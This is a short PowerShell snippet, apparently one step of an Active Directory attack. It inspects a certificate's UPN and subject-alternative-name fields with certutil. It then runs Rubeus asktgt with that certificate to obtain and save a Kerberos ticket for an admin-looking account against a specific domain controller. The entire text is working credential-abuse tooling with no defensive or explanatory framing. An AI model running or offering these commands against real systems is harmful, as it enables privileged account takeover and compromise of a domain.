"=== SANLINES"
& certutil -dump C:\Temp\ad.pem 2>&1 | findstr /i "upn alternative principal subject template notafter"
"=== ASKTGT"
$o = & C:\Temp\Rubeus.exe asktgt /user:adm.r.cruz /certificate:C:\Temp\ad.pfx /password:<PFX file password> /domain:corp.mizanchain.com /dc:10.10.1.10 /outfile:C:\Temp\ad2.kirbi /nowrap 2>&1 | Out-String
$o.Substring([Math]::Max(0,$o.Length-1800))
"=== SIZE"
if(Test-Path C:\Temp\ad2.kirbi){ (Get-Item C:\Temp\ad2.kirbi).Length }